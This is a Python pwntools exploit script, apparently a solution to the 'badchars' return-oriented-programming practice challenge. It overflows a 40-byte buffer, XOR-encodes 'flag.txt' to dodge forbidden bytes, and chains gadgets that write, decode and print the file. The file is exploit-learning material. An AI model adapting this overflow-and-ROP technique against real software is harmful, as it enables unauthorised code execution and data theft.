from pwn import *

# badchars nya: "x, g, a, ."
p = process("./badchars")

buffer = b'A' * 40
ret = p64(0x4004ee)
rdi = p64(0x4006a3)
dataAddr_int = 0x601030
dataAddr = p64(0x601030)
printfileAddr = p64(0x400510)

strings = 'flag.txt'
xor_key = 0x02 #hex B

strings_xor = bytes(i ^ xor_key for i in strings.encode())
print(strings_xor)

popReg14_15 = p64(0x4006a0)
popReg12_15 = p64(0x40069c)
popReg15 = p64(0x4006a2)
movToDataAddr = p64(0x400634)
xorDataAdrr = p64(0x400628)

payload = buffer
payload += ret
payload += popReg12_15
payload += strings_xor
payload += dataAddr
payload += p64(xor_key)
payload += dataAddr

#gadgetcalling
payload += movToDataAddr
for i in range(0, len(strings_xor)):
    payload += xorDataAdrr
    dataAddr_int = dataAddr_int + 1
    payload += popReg15
    payload += p64(dataAddr_int)

payload += rdi
payload += p64(dataAddr_int - len(strings_xor))
payload += printfileAddr


badchars = b'xga.'
assert not any(b in badchars for b in strings_xor), "badchar found!"   

p.sendline(payload)
p.interactive()

